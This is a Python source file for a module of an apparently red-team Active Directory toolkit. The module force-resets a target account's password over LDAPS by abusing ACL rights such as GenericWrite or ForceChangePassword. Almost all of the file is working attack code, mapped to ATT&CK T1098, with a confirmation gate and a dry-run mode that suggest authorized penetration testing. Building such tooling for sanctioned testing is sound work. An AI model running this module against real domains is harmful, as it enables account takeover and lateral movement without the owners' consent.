"""rpc.set-password — abuse GenericWrite / Owns / ForceChangePassword
ExtendedRight to force-reset a principal's password without the old one
(DESIGN.md §5.6 "ACL abuse"). Mirrors `net rpc password` / PowerView's
Set-DomainUserPassword / bloodyAD's `set password` — the "rpc" group name
reflects that lineage, even though this particular module writes over
LDAPS rather than an actual RPC call (see proto/rpc_client.py for the
module that does speak real SAMR/LSARPC/SRVSVC over DCE/RPC).

STATE_CHANGING: it actually writes `unicodePwd`, so it goes through the
engine's confirmation gate (DESIGN.md §8.2) like every other write action.
Requires an encrypted LDAP channel (connect(use_ssl=True)) — AD refuses this
write over plaintext LDAP.
"""
from __future__ import annotations

from froot.core.module import Finding, Impact, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.ldap_client import LdapClient


class SetPasswordModule(Module):
    id = "rpc.set-password"
    phase = Phase.ACCESS
    attack_ids = ("T1098",)
    impact = Impact.STATE_CHANGING
    summary = "Force-reset a principal's password by abusing GenericWrite/ForceChangePassword/Owns"
    mirrors = "net rpc password / PowerView Set-DomainUserPassword / bloodyAD set password"
    requires = ("LDAP_REACHABLE", "VALID_CREDENTIAL")
    options = (
        (("--principal",), {"required": True, "help": "account whose password to reset (sAMAccountName or DN)"}),
        (("--new-password",), {"required": True, "help": "new password to set on the target account"}),
    )

    def help_text(self) -> str:
        # Module.help_text() renders "froot <phase.value> ..." — phase stays
        # Phase.ACCESS (shared core enum, see cli/commands.py's
        # PHASE_GROUP_NAMES), but the CLI group above it is displayed as
        # "rpc", so patch just that one word rather than duplicating the
        # whole base implementation here.
        return super().help_text().replace(f"froot {self.phase.value} ", "froot rpc ", 1)

    def _resolve_dn(self, ctx: ModuleContext, client: LdapClient) -> str:
        principal = ctx.params["principal"]
        # Resolved live over LDAP on every call (LdapClient.resolve_dn) —
        # no dependency on the local graph db / a prior `enum` run. A "="
        # means the operator already passed a DN directly.
        return principal if "=" in principal else client.resolve_dn(principal)

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        new_password = ctx.params["new_password"]

        client = LdapClient(target, ctx.auth).connect(use_ssl=True)
        try:
            dn = self._resolve_dn(ctx, client)
            client.set_password(dn, new_password)
        finally:
            client.close()

        return ModuleResult(
            findings=[Finding(summary=f"reset password for '{dn}'", severity="high", data={"dn": dn})]
        )

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        # Plain (non-SSL) connection is enough for a read-only name
        # resolution — only the real write in run() needs LDAPS.
        client = LdapClient(target, ctx.auth).connect()
        try:
            dn = self._resolve_dn(ctx, client)
        finally:
            client.close()
        return ModuleResult(
            findings=[
                Finding(
                    summary=f"would force-reset the password of '{dn}' over LDAPS (no write performed)"
                )
            ]
        )


default_registry.register(SetPasswordModule())
